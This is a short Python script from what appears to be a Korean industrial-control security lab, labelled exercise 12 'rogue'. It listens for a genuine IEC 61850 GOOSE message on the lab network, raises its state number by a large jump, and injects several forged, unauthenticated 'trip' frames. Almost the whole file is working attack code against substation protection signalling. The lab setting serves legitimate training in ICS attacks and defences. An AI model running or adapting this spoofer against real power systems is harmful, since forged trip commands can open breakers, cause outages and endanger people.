"""실습 12 rogue: 정상 GOOSE를 한 번 엿보고, 상태 번호를 크게 올린 '트립' 프레임을 보낸다.

사용: python3 goose_spoof.py [--jump 1000] [--count 5]
"""
import argparse, sys, time
sys.path.insert(0, "/lab/labs/ch12")
from gooselib import *

ap = argparse.ArgumentParser()
ap.add_argument("--jump", type=int, default=1000)
ap.add_argument("--count", type=int, default=5)
a = ap.parse_args()
ifc = iface_for("10.80.0."); s = raw_socket(ifc); src = mac_of(ifc)
s.settimeout(5)
while True:
    d = parse_frame(s.recv(2048))
    if d and d.get("gocb") == GOCB:
        break
print(f"[rogue] 엿본 GOOSE: {d['gocb']} stNum={d['st']} sqNum={d['sq']} 보낸 MAC {d['src']}")
st = d["st"] + a.jump
for i in range(a.count):
    s.send(build_frame(src, st, i, True))
    time.sleep(0.05)
print(f"[rogue] 트립 프레임 {a.count}개 보냄 (stNum={st}, 인증 태그 없음)")
